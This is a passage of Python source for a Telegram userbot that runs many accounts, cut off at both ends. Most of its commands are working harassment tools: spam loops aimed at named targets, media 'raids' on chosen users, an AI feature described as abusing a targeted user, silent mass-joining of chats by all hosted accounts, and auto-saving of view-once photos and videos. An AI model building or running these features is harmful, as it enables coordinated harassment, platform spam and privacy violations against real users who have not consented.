            await asyncio.sleep(2.0)

async def gcpfp_loop(client, chat_id: int, file_path: str, state: AccountState):
    while True:
        try:
            uploaded_file = await client.upload_file(file_path)
            await client(EditPhotoRequest(
                channel=chat_id,
                photo=InputChatUploadedPhoto(file=uploaded_file)
            ))
            await asyncio.sleep(3.5) 
        except asyncio.CancelledError:
            break
        except FloodWaitError as fw:
            await asyncio.sleep(fw.seconds + 1)
        except Exception:
            await asyncio.sleep(3.5)

async def cspam_loop(client, cid: int, target_name: str, reply_to_id: int, state: AccountState):
    while True:
        for text in CUSTOM_SPAM_TEXTS:
            try:
                filled = text.replace("{name}", target_name).replace("{target}", target_name)
                await client.send_message(cid, filled, reply_to=reply_to_id if reply_to_id else None, parse_mode='md')
                await asyncio.sleep(state.get_delay("spam"))
            except asyncio.CancelledError: return
            except FloodWaitError as fw: await asyncio.sleep(fw.seconds + 1)
            except Exception: return

# ────────────────────────────────────────────────
#               INTEGRATED COMMANDS
# ────────────────────────────────────────────────

@register_cmd("spamwave")
async def cmd_spamwave(event, arg, state):
    if not arg: return await safe_edit(event, "❌ **Provide text for the spam wave!**")
    with suppress(Exception): await event.delete()
    for i in range(1, 7):
        try:
            await event.client.send_message(event.chat_id, f"{arg} " * i)
            await asyncio.sleep(0.5)
        except Exception: pass

@register_cmd("addmix")
async def cmd_addmix(event, arg, state):
    args = arg.split(maxsplit=1)
    if len(args) < 2:
        return await safe_edit(event, "❌ **Usage:** `.addmix <preset_name> <text>`\nExample: `.addmix list1 Hello {target}!`")
    
    p_name = args[0].lower()
    text = args[1].strip()
    
    if p_name not in state.mixloop_cfg:
        state.mixloop_cfg[p_name] = []
        
    state.mixloop_cfg[p_name].append(text)
    await safe_edit(event, f"✅ **Added to preset `{p_name}`!**\nTotal in this list: `{len(state.mixloop_cfg[p_name])}`")

@register_cmd("mixlist")
async def cmd_mixlist(event, _, state):
    if not state.mixloop_cfg:
        return await safe_edit(event, "❌ **No mixloop presets saved.**")
    
    msg = "📂 **Saved MixLoop Presets:**\n\n"
    for p_name, texts in state.mixloop_cfg.items():
        msg += f"🔹 `{p_name}` - {len(texts)} texts\n"
    await safe_edit(event, msg)

@register_cmd("cspam")
async def cmd_cspam_u(event, arg, state):
    cid = event.chat_id
    target_name = arg.strip()
    reply = await event.get_reply_message()
    rid = reply.id if reply else 0
    
    if not target_name and event.is_reply:
        res = await resolve_user(event, "")
        if res:
            target_name = res[1]
            
    if not target_name:
        return await safe_edit(event, "❌ **Usage:** `.cspam <name>` or reply to a user.")
        
    await state.start_task("cspam", cspam_loop(event.client, cid, target_name, rid, state))
    await safe_edit(event, f"🔥 **Custom Spam Matrix Engaged on {target_name}.**")

@register_cmd("stopcspam")
async def cmd_stopcspam_u(event, _, state):
    if await state.stop_task("cspam"):
        await safe_edit(event, "✅ **Custom Spam Matrix Stopped Successfully.**")
    else:
        await safe_edit(event, "❌ **No active custom spam running right now.**")

@register_cmd("clearmix")
async def cmd_clearmix(event, arg, state):
    p_name = arg.strip().lower()
    if not p_name:
        return await safe_edit(event, "❌ **Provide a preset name to clear.**\nUsage: `.clearmix <preset_name>`")
    
    if p_name in state.mixloop_cfg:
        del state.mixloop_cfg[p_name]
        await safe_edit(event, f"✅ **Preset `{p_name}` cleared!**")
    else:
        await safe_edit(event, f"❌ **Preset `{p_name}` not found.**")

@register_cmd("mixloop", needs_reply=False)
async def cmd_mixloop(event, arg, state):
    args = arg.split(maxsplit=1)
    if not args:
        return await safe_edit(event, "❌ **Usage:** `.mixloop <preset_name> [target]` (or reply to target)")
        
    p_name = args[0].lower()
    target_arg = args[1] if len(args) > 1 else ""
    
    texts = state.mixloop_cfg.get(p_name, [])
    if not texts:
        return await safe_edit(event, f"❌ **No texts found in preset `{p_name}`!**")
        
    res = await resolve_user(event, target_arg)
    if not res: 
        return await safe_edit(event, "❌ **Specify a target!** Reply to a user or pass their ID/Username.")
        
    tid, tname = res
    if is_sudo(tid): 
        return await safe_edit(event, "❌ **Target is protected.**")
        
    reply = await event.get_reply_message()
    rid = reply.id if reply else 0
    
    await state.start_task("mixloop", mixloop_task(event.client, event.chat_id, tid, tname, rid, p_name, state))
    await safe_edit(event, f"🌪 **MixLoop `{p_name}` Engaged on {tname}!**\nCycling `{len(texts)}` messages.")

@register_cmd("stopmix")
async def cmd_stopmix(event, _, state):
    if await state.stop_task("mixloop"):
        await safe_edit(event, "✅ **Mixloop Stopped Successfully.**")
    else:
        await safe_edit(event, "❌ **No active MixLoop running right now.**")

@register_cmd("purge", needs_reply=True)
async def cmd_purge(event, arg, state):
    reply = await event.get_reply_message()
    await safe_edit(event, "⏳ **Purging messages...**")
    try:
        msg_ids = []
        async for msg in event.client.iter_messages(event.chat_id, min_id=reply.id - 1, max_id=event.id + 1):
            msg_ids.append(msg.id)
        if msg_ids:
            await event.client.delete_messages(event.chat_id, msg_ids)
        info = await event.client.send_message(event.chat_id, f"✅ **Successfully Purged {len(msg_ids)} messages!**")
        await asyncio.sleep(3)
        await info.delete()
    except Exception as e:
        await safe_edit(event, f"❌ **Purge Failed:** `{str(e)[:40]}`")

@register_cmd("autoblock")
async def cmd_autoblock(event, arg, state):
    arg = arg.strip().lower()
    if arg == "on":
        state.autoblock = True
        await safe_edit(event, "✅ **Auto-Block Enabled!** Anyone messaging you in PM will be blocked.")
    elif arg == "off":
        state.autoblock = False
        await safe_edit(event, "❌ **Auto-Block Disabled!** PMs are open.")
    else:
        await safe_edit(event, "ℹ️ **Usage:** `.autoblock on` or `.autoblock off`")

@register_cmd("ai")
async def cmd_ai(event, arg, state):
    if not arg: return await safe_edit(event, "❌ **Ask the AI something!**")
    await safe_edit(event, "⏳ **AI is thinking...**")
    resp = await get_ai_response(arg, event.chat_id, state)
    await safe_edit(event, f"🤖 **AI Response:**\n\n{resp}", use_font=False)

@register_cmd("autoai")
async def cmd_autoai(event, arg, state):
    arg = arg.strip().lower()
    if arg == "on":
        state.ai_chat_active[event.chat_id] = True
        await safe_edit(event, "✅ **Auto-AI Enabled!** Bot will now reply to messages in this chat.")
    elif arg == "off":
        state.ai_chat_active[event.chat_id] = False
        await safe_edit(event, "❌ **Auto-AI Disabled!**")
    else:
        await safe_edit(event, "ℹ️ **Usage:** `.autoai on` or `.autoai off`")

@register_cmd("roast")
async def cmd_roast(event, arg, state):
    res = await resolve_user(event, arg)
    target_name = res[1] if res else "User"
    roast = get_savage_response("")
    await safe_edit(event, f"🔥 **{target_name}**, {roast}")

# ──────── M-REPLY COMMANDS (JPEG & CLEAR) ────────

@register_cmd("addmreply", needs_reply=True)
async def cmd_addmreply(event, arg, state):
    reply = await event.get_reply_message()
    if not reply:
        return await safe_edit(event, "❌ **Reply to a photo, sticker, video, or text to add it.**")
    
    pool = _load_pool()
    if getattr(reply, 'media', None):
        # M-REPLY FIX: explicitly downloading as .jpg to force image format.
        path = os.path.join(MEDIA_STORE_PATH, f"{uuid.uuid4()}.jpg")
        downloaded = await reply.download_media(file=path)
        if downloaded:
            pool.append({
                "type": "media",
                "path": os.path.abspath(downloaded),
                "text": reply.text or ""
            })
            _save_pool(pool)
            await safe_edit(event, f"✅ **Media saved to pool as JPEG! Total items:** `{len(pool)}`")
        else:
            await safe_edit(event, "❌ **Failed to download media asset.**")
    elif reply.text:
        pool.append({"type": "text", "data": reply.text})
        _save_pool(pool)
        await safe_edit(event, f"✅ **Text added to pool! Total items:** `{len(pool)}`")

@register_cmd(["delmreply", "clearmreply"])
async def cmd_clearmreply(event, arg, state):
    pool = _load_pool()
    if not pool:
        return await safe_edit(event, "❌ **M-Reply pool is already empty.**")
        
    # Delete saved media files from storage
    if os.path.exists(MEDIA_STORE_PATH):
        for file in os.listdir(MEDIA_STORE_PATH):
            with suppress(Exception):
                os.remove(os.path.join(MEDIA_STORE_PATH, file))
                
    # Clear the database
    _save_pool([])
    
    # Also stop any running mreply raids just to be safe
    state.mreply_users.clear()
    save_user_state_data(state.owner_id, [], {str(k): list(v) for k, v in getattr(state, 'dm_locks', {}).items()})
    
    await safe_edit(event, f"✅ **Successfully deleted all items and photos from M-Reply pool!**")

@register_cmd("mreply")
async def cmd_mreply(event, arg, state):
    targets = await get_targets(event, arg)
    if not targets: 
        if event.is_private:
            targets.add(event.chat_id)
        else:
            return await safe_edit(event, "❌ **Specify a target!** Reply to a user or pass @username.")
    
    pool = _load_pool()
    if not pool:
        return await safe_edit(event, "❌ **Your M-Reply pool is empty! Reply to an image with `.addmreply` first.**")
        
    if not hasattr(state, 'mreply_users'): 
        state.mreply_users = set()
    
    for uid in targets:
        state.mreply_users.add(uid)
        
    save_user_state_data(state.owner_id, list(state.mreply_users), {str(k): list(v) for k, v in getattr(state, 'dm_locks', {}).items()})
    await safe_edit(event, f"📸 **M-Reply Raid Engaged on `{len(targets)}` user(s)!** (Items: `{len(pool)}`)")

@register_cmd("smreply")
async def cmd_smreply(event, arg, state):
    targets = await get_targets(event, arg)
    if hasattr(state, 'mreply_users'):
        if targets:
            for uid in targets: 
                state.mreply_users.discard(uid)
            await safe_edit(event, "✅ **Target removed from M-Reply Raid.**")
        else:
            state.mreply_users.clear()
            await safe_edit(event, "✅ **All M-Reply Raids stopped globally.**")
        save_user_state_data(state.owner_id, list(state.mreply_users), {str(k): list(v) for k, v in getattr(state, 'dm_locks', {}).items()})
    else:
        await safe_edit(event, "✅ **No active M-Reply Raids.**")

# ────────────────────────────────────────────────

@register_cmd("sysinfo")
async def cmd_sysinfo(event, arg, state):
    uptime = max(0, int(time.time() - START_TIME))
    m, s = divmod(uptime, 60)
    h, m = divmod(m, 60)
    
    txt = f"💻 **System Matrix Info** 💻\n\n"
    txt += f"🐍 **Python:** `{platform.python_version()}`\n"
    txt += f"⚙️ **OS:** `{platform.system()} {platform.release()}`\n"
    txt += f"⏱ **Uptime:** `{h}h {m}m {s}s`\n"
    
    await safe_edit(event, txt, use_font=False)

@register_cmd("antispam", group_only=True)
async def cmd_antispam(event, arg, state):
    arg = arg.strip().lower()
    if arg == "on":
        state.antispam[event.chat_id] = True
        await safe_edit(event, "🛡 **Anti-Spam Enabled!** (Links and Forwards by normal users will be deleted automatically)")
    elif arg == "off":
        state.antispam[event.chat_id] = False
        await safe_edit(event, "❌ **Anti-Spam Disabled!**")
    else:
        await safe_edit(event, "ℹ️ **Usage:** `.antispam on` or `.antispam off`")

@register_cmd("lockdown", group_only=True)
async def cmd_lockdown(event, arg, state):
    arg = arg.strip().lower()
    try:
        if arg == "on":
            await event.client(functions.channels.EditChatDefaultBannedRightsRequest(
                channel=event.chat_id,
                banned_rights=ChatBannedRights(
                    until_date=None, send_messages=True, send_media=True,
                    send_stickers=True, send_gifs=True, send_games=True,
                    send_inline=True, embed_links=True
                )
            ))
            await safe_edit(event, "🔒 **LOCKDOWN INITIATED!** Group is completely locked.")
        elif arg == "off":
            await event.client(functions.channels.EditChatDefaultBannedRightsRequest(
                channel=event.chat_id,
                banned_rights=ChatBannedRights(until_date=None, send_messages=False)
            ))
            await safe_edit(event, "🔓 **LOCKDOWN LIFTED!** Users can chat again.")
        else:
            await safe_edit(event, "ℹ️ **Usage:** `.lockdown on` or `.lockdown off`")
    except Exception as e:
        await safe_edit(event, f"❌ **Error:** `{str(e)[:40]}` (Make sure you are an admin with right permissions).")

@register_cmd("lockname", group_only=True)
async def cmd_lockname(event, arg, state):
    if not hasattr(state, 'locked_names'): state.locked_names = {}
        
    if arg.lower() == "off":
        if event.chat_id in state.locked_names:
            del state.locked_names[event.chat_id]
        return await safe_edit(event, "✅ **Group Name Lock Disabled.**")
        
    chat = await event.client.get_entity(event.chat_id)
    locked_name = arg if arg else chat.title
    
    state.locked_names[event.chat_id] = locked_name
    with suppress(Exception):
        await event.client(functions.channels.EditTitleRequest(channel=event.chat_id, title=locked_name))
        
    await safe_edit(event, f"🔒 **Group Name Locked to:** `{locked_name}`\nAnyone trying to change it will be reverted instantly.")

@register_cmd("lockpfp", group_only=True)
async def cmd_lockpfp(event, arg, state):
    if not hasattr(state, 'locked_pfps'): state.locked_pfps = {}
        
    if arg.lower() == "off":
        if event.chat_id in state.locked_pfps:
            del state.locked_pfps[event.chat_id]
        return await safe_edit(event, "✅ **Group PFP Lock Disabled.**")
        
    reply = await event.get_reply_message()
    if reply and getattr(reply, 'media', None):
        await safe_edit(event, "⏳ **Downloading and Locking Group PFP...**")
        photo_path = await event.client.download_media(reply, TEMP_PATH)
        state.locked_pfps[event.chat_id] = photo_path
        
        with suppress(Exception):
            uploaded_file = await event.client.upload_file(photo_path)
            await event.client(functions.channels.EditPhotoRequest(
                channel=event.chat_id,
                photo=types.InputChatUploadedPhoto(file=uploaded_file)
            ))
        await safe_edit(event, "🔒 **Group PFP Locked to this image!**\nAnyone trying to change/delete it will be reverted instantly.")
    else:
        await safe_edit(event, "❌ **Reply to an image to lock it as the group PFP.**\nUse `.lockpfp off` to unlock.")

@register_cmd("tr")
async def cmd_translate(event, arg, state):
    reply = await event.get_reply_message()
    text_to_tr = arg if arg else (reply.text if reply else None)
    
    if not text_to_tr: 
        return await safe_edit(event, "❌ **Provide text or reply to a message to translate.**")
        
    await safe_edit(event, "⏳ **Translating to English...**")
    try:
        url = "https://translate.googleapis.com/translate_a/single"
        params = {"client": "gtx", "sl": "auto", "tl": "en", "dt": "t", "q": text_to_tr}
        req = requests.get(url, params=params)
        res = req.json()
        translated = "".join([sentence[0] for sentence in res[0]])
        await safe_edit(event, f"🌐 **Translation:**\n`{translated}`", use_font=False)
    except Exception as e:
        await safe_edit(event, f"❌ **Translation failed:** `{str(e)[:40]}`")

@register_cmd("steal", needs_reply=True)
async def cmd_steal(event, arg, state):
    reply = await event.get_reply_message()
    if not reply or not reply.media:
        return await safe_edit(event, "❌ **Reply to a sticker, photo, or file to steal it.**")
        
    await safe_edit(event, "⏳ **Stealing...**")
    try:
        path = await event.client.download_media(reply, TEMP_PATH)
        await event.client.send_file(event.chat_id, path, caption="🥷 **Stolen Successfully!**")
        os.remove(path)
        with suppress(Exception): await event.delete()
    except Exception as e:
        await safe_edit(event, f"❌ **Failed to steal:** `{str(e)[:40]}`")

@register_cmd("emoloop")
async def cmd_emoloop(event, arg, state):
    if not event.is_reply: 
        return await safe_edit(event, "❌ **Reply to a target's message first!**")
    if not arg: 
        return await safe_edit(event, "❌ **Provide the base text!**\nUsage: `.emoloop <your text>`")
    
    reply = await event.get_reply_message()
    await state.start_task("emoloop", emoloop_task(event.client, event.chat_id, reply.id, arg, state))
    await safe_edit(event, f"✅ **EMOJI LOOP ENGAGED**\nSpamming: `{arg} [random emoji]`")

@register_cmd("stopemoloop")
async def cmd_stopemoloop(event, _, state):
    if await state.stop_task("emoloop"):
        await safe_edit(event, "✅ **Emo-Loop Stopped.**")
    else:
        await safe_edit(event, "❌ **No Emo-Loop is currently running.**")

@register_cmd("airoast", needs_reply=True)
async def cmd_airoast(event, arg, state):
    targets = await get_targets(event, arg)
    if not targets: return await safe_edit(event, "❌ **No Valid Target**")
    for uid in targets: state.airoast_users.add(uid)
    await safe_edit(event, "✅ **AI ROAST ENGAGED!** The Neural Net will now dynamically abuse this user.")

@register_cmd("sairoast")
async def cmd_sairoast(event, arg, state):
    targets = await get_targets(event, arg)
    if targets:
        for uid in targets:
            state.airoast_users.discard(uid)
        await safe_edit(event, "✅ **Target removed from AI Roast.**")
    else:
        state.airoast_users.clear()
        await safe_edit(event, "✅ **All AI Roasts stopped globally.**")

@register_cmd(["onetime", "save1t", "1time"])
async def cmd_onetime_toggle(event, arg, state):
    sub = (arg or "").strip().lower()
    if sub in ("on", "enable", "1", "true"):
        state.save_one_time = True
        await safe_edit(event, "✅ **1-Time Media Auto-Save Enabled!** View-once photos/videos will auto-save to Saved Messages.")
    elif sub in ("off", "disable", "0", "false"):
        state.save_one_time = False
        await safe_edit(event, "❌ **1-Time Media Auto-Save Disabled!**")
    else:
        status = "ON" if state.save_one_time else "OFF"
        await safe_edit(event, f"📸 **1-Time Auto-Save Status:** `{status}`\nUsage: `.onetime on` or `.onetime off`")

@register_cmd("autofont")
async def cmd_autofont(event, arg, state):
    arg = arg.strip().lower()
    if arg == "on":
        state.autofont = True
        await safe_edit(event, "✅ **Auto-Font Enabled!** Your normal text will now be converted to a stylish font.")
    elif arg == "off":
        state.autofont = False
        await safe_edit(event, "❌ **Auto-Font Disabled!** Normal text format has been restored.")
    else:
        status = "ON" if state.autofont else "OFF"
        await safe_edit(event, f"🔠 **Auto-Font Status:** `{status}`\nSend `.autofont on` or `.autofont off` to toggle.")

@register_cmd(["all", "heylol"])
async def cmd_summon_all_bots(event, arg, state):
    if not is_sudo(event.sender_id) and event.sender_id != state.owner_id:
        return await safe_edit(event, "❌ **Access Denied:** Only the Master Owner can use this command.")

    if not arg:
        return await safe_edit(event, "❌ **Usage:** `.summonall <@username or https://t.me/+invite_link>`")

    await safe_edit(event, f"🔄 **Summoning {len(active_clients)} hosted bots...**\nGuiding them to join silently.")
    
    success_count = 0
    link = arg.strip()
    is_private = "+" in link or "joinchat" in link
    
    if is_private:
        hash_val = link.split("+")[-1] if "+" in link else link.split("joinchat/")[-1].strip("/")
    
    for cid, client in active_clients.items():
        try:
            if is_private:
                chat = await client(ImportChatInviteRequest(hash_val))
                chat_obj = chat.chats[0]
            else:
                chat = await client(JoinChannelRequest(link))
                chat_obj = chat.chats[0]
            
            await asyncio.sleep(1.5)
            
            try:
                chat_entity = await client.get_input_entity(chat_obj)
            except Exception:
                chat_entity = await client.get_input_entity(chat_obj.id)
            
            with suppress(Exception):
                await client(UpdateNotifySettingsRequest(
                    peer=types.InputNotifyPeer(peer=chat_entity),
                    settings=InputPeerNotifySettings(mute_until=2147483647)
                ))
            
            with suppress(Exception):
                await client(functions.folders.EditPeerFoldersRequest(
                    folder_peers=[types.InputFolderPeer(
                        peer=chat_entity,
                        folder_id=1
                    )]
                ))
                
            success_count += 1
            await asyncio.sleep(0.5)
            
        except FloodWaitError as fw:
            await asyncio.sleep(fw.seconds + 1)
        except Exception:
            continue
            
    await safe_edit(event, f"✅ **Summon Protocol Complete!**\n\n🤖 **Silently Joined & Muted:** `{success_count}/{len(active_clients)}` bots.")

@register_cmd("leave")
async def cmd_leave_all_bots(event, arg, state):
    if not is_sudo(event.sender_id) and event.sender_id != state.owner_id:
        return await safe_edit(event, "❌ **Access Denied:** Only the Master Owner can use this command.")

    target_arg = (arg or "").strip()
    await safe_edit(event, f"🚪 **Leaving {len(active_clients)} hosted bots...**")

    left_count = 0
    for cid, client in list(active_clients.items()):
        try:
            if target_arg:
                ent = await client.get_entity(target_arg)
                await client.delete_dialog(ent)
            else:
                await client.delete_dialog(event.chat_id)
            left_count += 1
            await asyncio.sleep(0.4)
        except FloodWaitError as fw:
            await asyncio.sleep(fw.seconds + 1)
        except Exception:
            continue

    await safe_edit(event, f"✅ **Leave Protocol Complete!**\n\n🚪 **Left from:** `{left_count}/{len(active_clients)}` bots.")

@register_cmd("livestatus")
async def cmd_live_status_Dark(event, _, state):
    if not is_sudo(event.sender_id) and event.sender_id != state.owner_id:
        return await safe_edit(event, "❌ **Access Denied:** Only the Master Owner can check global status.")

    msg = await safe_edit(event, "📡 **Scanning Matrix For Active Operations...**")
    
    if not GLOBAL_STATES:
        return await msg.edit("❌ **No active bots found in the global matrix.**")

    text = "📊 **GLOBAL BOTS LIVE STATUS** 📊\n\n"
    active_bots = 0
    total_bots = len(GLOBAL_STATES)
    
    for session_name, acc_state in GLOBAL_STATES.items():
        owner = acc_state.owner_id
        
        tasks = list(acc_state.running_tasks.keys())
        if acc_state.FASTGC_STATE.get("active"):
            tasks.append("fastgc")
            
        passives = []
        if acc_state.reply_users or acc_state.replygod_users or acc_state.replynab_users or acc_state.rr_users: 
            passives.append("ReplyRaids")
        if acc_state.slide_targets: 
            passives.append("TargetSlide")
        if acc_state.swipe_active: 
            passives.append("CloneSwipe")
        if acc_state.target_cfg:
            passives.append("AutoRespond")
        
        if not tasks and not passives:
            status = "🟢 `IDLE`"
        else:
            status = "🔴 `ACTIVE/BUSY`"
            active_bots += 1
            
        loop_str = ", ".join(tasks) if tasks else "None"
        passive_str = ", ".join(passives) if passives else "None"
        
        text += f"🤖 **Bot [ID: `{owner}`]** - {status}\n"
        text += f" ├ 🔄 **Loops:** `{loop_str}`\n"
        text += f" └ 🎯 **Passives:** `{passive_str}`\n\n"
        
        if len(text) > 3500:
            await event.client.send_message(event.chat_id, text)
            text = ""

    if text:
        text += f"📈 **Summary:** `{active_bots}/{total_bots}` bots are currently running operations."
        await event.client.send_message(event.chat_id, text)
        
    with suppress(Exception):
        await msg.delete()

@register_cmd("say")
async def cmd_say_Dark(event, arg, state):
    if not arg:
        return
    await event.client.send_message(event.chat_id, arg)

@register_cmd(["menu", "menu1", "menu2", "menu3", "menu4", "menu5", "menu6", "menu7", "menu8", "menu9", "menu10", "menu11", "menu12", "menu13"])
async def cmd_custom_menu(event, arg, state):
    p = state.prefix
    try:
        me = await event.client.get_me()
        acc_name = me.first_name or "USER"
    except Exception:
        acc_name = "USER"

    raw_cmd = event.raw_text.split()[0].lower()
    cmd = raw_cmd.replace(p, "").replace("§", "")

    uptime_sec = max(0, int(time.time() - START_TIME))
    m, s = divmod(uptime_sec, 60)
    h, m = divmod(m, 60)
    uptime_str = f"{h}h {m}m"

    header = f"""
┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
   ☠️ ** 𝐔𝐒𝐄𝐑𝐁𝐎𝐓 𝐌𝐀𝐓𝐑𝐈𝐗** ☠️
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛
> **👤 Usᴇʀ:** `{acc_name}`  •  **⚡ Pʀᴇғɪx:** `{p}`
> **⏱️ Uᴘᴛɪᴍᴇ:** `{uptime_str}`  •  **🐍 Pʏ:** `{platform.python_version()}`
"""

    if cmd == "menu1":
        body = f"""
> ❖ **𝟎𝟏 ▸ 𝐀𝐂𝐓𝐈𝐕𝐄 𝐀𝐒𝐒𝐀𝐔𝐋𝐓𝐒** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> ⚡ **`{p}assault`** — *Cᴏɴᴛɪɴᴜᴏᴜs Tᴇxᴛ Aᴛᴛᴀᴄᴋ*
> ⚡ **`{p}spamwave`** — *Pʀᴏɢʀᴇssɪᴠᴇ Sᴘᴀᴍ Wᴀᴠᴇs*
> ⚡ **`{p}textloop`** — *Iɴғɪɴɪᴛᴇ Tᴇxᴛ Lᴏᴏᴘ*
> ⚡ **`{p}imgloop`** — *Cᴏɴᴛɪɴᴜᴏᴜs Mᴇᴅɪᴀ Sᴘᴀᴍ*
> ⚡ **`{p}mixloop`** — *Mᴜʟᴛɪ-Pʀᴇsᴇᴛ Sᴘᴀᴍ*
> ⚡ **`{p}cspam`** — *Cᴜsᴛᴏᴍ Aʀᴛ/Tᴇxᴛ Lᴏᴏᴘ*
> ⚡ **`{p}fspam`** — *Fᴏʀᴡᴀʀᴅ Sᴘᴀᴍ Lᴏᴏᴘ*
> ⚡ **`{p}copytext`** — *Lᴏᴀᴅ `<slide/reply/raid>`*"""

    elif cmd == "menu2":
        body = f"""
> ❖ **𝟎𝟐 ▸ 𝐏𝐀𝐒𝐒𝐈𝐕𝐄 𝐑𝐀𝐈𝐃𝐒** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> 🩸 **`{p}reply`** | **`{p}xreply`** | **`{p}rs`** — *Aᴜᴛᴏ-Rᴇᴘʟʏ Rᴀɪᴅs*
> 🩸 **`{p}mreply`** | **`{p}smreply`** — *Mᴇᴅɪᴀ Aᴜᴛᴏ-Rᴇᴘʟʏ*
> 🩸 **`{p}addmreply`** | **`{p}delmreply`** — *Mᴇᴅɪᴀ Pᴏᴏʟ*
> 🩸 **`{p}heart`** | **`{p}flag`** — *Eᴍᴏᴊɪ Rᴇᴘʟʏ Rᴀɪᴅs*
> 🩸 **`{p}replynav`** — *Cᴜsᴛᴏᴍ Sᴛʀɪɴɢ Rᴇᴘʟɪᴇs*"""
        
    elif cmd == "menu3":
        body = f"""
> ❖ **𝟎𝟑 ▸ 𝐀𝐔𝐓𝐎𝐌𝐀𝐓𝐈𝐎𝐍 & 𝐋𝐎𝐎𝐏𝐒** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> 🔄 **`{p}emoloop`** — *Rᴏᴛᴀᴛɪɴɢ Eᴍᴏᴊɪ Lᴏᴏᴘ*
> 🔄 **`{p}pingall`** — *Mᴇɴᴛɪᴏɴ Aʟʟ Iɴ Lᴏᴏᴘ*
> 🔄 **`{p}loopclean`** — *Sᴛᴏᴘ Aʟʟ Aᴄᴛɪᴠᴇ Lᴏᴏᴘs*
> 🔄 **`{p}wipehistory`** — *Aᴜᴛᴏ-Dᴇʟᴇᴛᴇ Tᴀʀɢᴇᴛ Msɢs*
> 🔄 **`{p}autorespond`** — *Kᴇʏᴡᴏʀᴅ Aᴜᴛᴏ-Rᴇᴘʟʏ*"""
        
    elif cmd == "menu4":
        body = f"""
> ❖ **𝟎𝟒 ▸ 𝐓𝐀𝐑𝐆𝐄𝐓 & 𝐒𝐋𝐈𝐃𝐄** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> 🎯 **`{p}slide`** — *Cᴏɴᴛɪɴᴜᴏᴜs Tᴀʀɢᴇᴛ Sʟɪᴅᴇ*
> 🎯 **`{p}addslide`** — *Aᴅᴅ Tᴇxᴛ Tᴏ Sʟɪᴅᴇ Pᴏᴏʟ*
> 🎯 **`{p}slidelist`** — *Vɪᴇᴡ Sʟɪᴅᴇ Pᴏᴏʟ*
> 🎯 **`{p}replyloop`** — *Iɴғɪɴɪᴛᴇ Rᴇᴘʟʏ Lᴏᴏᴘ*
> 🎯 **`{p}swipe`** — *Dʏɴᴀᴍɪᴄ Tᴇxᴛ Sᴡɪᴘᴇ*"""
        
    elif cmd == "menu5":
        body = f"""
> ❖ **𝟎𝟓 ▸ 𝐆𝐑𝐎𝐔𝐏 & 𝐀𝐃𝐌𝐈𝐍** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> 🛡️ **`{p}ban`** | **`{p}unban`** | **`{p}kick`** — *Mᴇᴍʙᴇʀ Cᴏɴᴛʀᴏʟ*
> 🛡️ **`{p}lock`** | **`{p}unlock`** — *Cʜᴀᴛ Pᴇʀᴍɪssɪᴏɴs*
> 🛡️ **`{p}lockdown`** `on/off` — *Hᴀʀᴅ Lᴏᴄᴋ Gʀᴏᴜᴘ*
> 🛡️ **`{p}ext`** — *Mᴜᴛᴇ Eᴠᴇʀʏᴏɴᴇ Iɴ Gᴄ*
> 🛡️ **`{p}purge`** | **`{p}del`** — *Bᴜʟᴋ/Sɪɴɢʟᴇ Dᴇʟᴇᴛᴇ*
> 🛡️ **`{p}mutechat`** | **`{p}unmutechat`** — *Aᴜᴛᴏ-Dᴇʟᴇᴛᴇ*"""
        
    elif cmd == "menu6":
        body = f"""
> ❖ **𝟎𝟔 ▸ 𝐌𝐔𝐓𝐄 & 𝐌𝐄𝐃𝐈𝐀** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> 🔇 **`{p}mute`** | **`{p}gmute`** | **`{p}mutelist`** — *Mᴜᴛᴇs*
> 🔇 **`{p}dmlock`** | **`{p}dmunlock`** — *Mᴇᴅɪᴀ/Lɪɴᴋ Lᴏᴄᴋ*
> 🔇 **`{p}lockname`** `<name/off>` — *Lᴏᴄᴋ Gᴄ Tɪᴛʟᴇ*
> 🔇 **`{p}lockpfp`** `[/off]` — *Lᴏᴄᴋ Gᴄ Aᴠᴀᴛᴀʀ*
> 🔇 **`{p}setgcname`** | **`{p}setgcpfp`** — *Cʜᴀɴɢᴇ Gᴄ*
> 🔇 **`{p}loopgcname`** | **`{p}loopgcpfp`** — *Lᴏᴏᴘ Gᴄ*"""
        
    elif cmd == "menu7":
        body = f"""
> ❖ **𝟎𝟕 ▸ 𝐒𝐔𝐃𝐎 & 𝐁𝐎𝐓𝐒** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> 👑 **`{p}giveadmin`** — *Pʀᴏᴍᴏᴛᴇ Usᴇʀ Tᴏ Aᴅᴍɪɴ*
> 👑 **`{p}addadmin`** | **`{p}deladmin`** — *Mᴀɴᴀɢᴇ Sᴜᴅᴏs*
> 👑 **`{p}admins`** — *Vɪᴇᴡ Aᴄᴛɪᴠᴇ Sᴜᴅᴏs*
> 👑 **`{p}bots`** — *Iɴᴊᴇᴄᴛ Sᴀᴠᴇᴅ Bᴏᴛs*
> 👑 **`{p}promotebots`** — *Pʀᴏᴍᴏᴛᴇ Aʟʟ Bᴏᴛs*
> 👑 **`{p}removebots`** — *Eᴊᴇᴄᴛ Aʟʟ Bᴏᴛs*"""
        
    elif cmd == "menu8":
        body = f"""
> ❖ **𝟎𝟖 ▸ 𝐀𝐈 & 𝐍𝐄𝐔𝐑𝐀𝐋 𝐍𝐄𝐓** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> 🤖 **`{p}ai`** — *Ask Nᴇᴜʀᴀʟ Aɪ*
> 🤖 **`{p}autoai`** `on/off` — *Aᴜᴛᴏ Aɪ Rᴇᴘʟʏ*
> 🤖 **`{p}roast`** — *Sᴀᴠᴀɢᴇ Aɪ Iɴsᴜʟᴛ*
> 🤖 **`{p}airoast`** — *Tᴀʀɢᴇᴛᴇᴅ Aɪ Aʙᴜsᴇ*"""
        
    elif cmd == "menu9":
        body = f"""
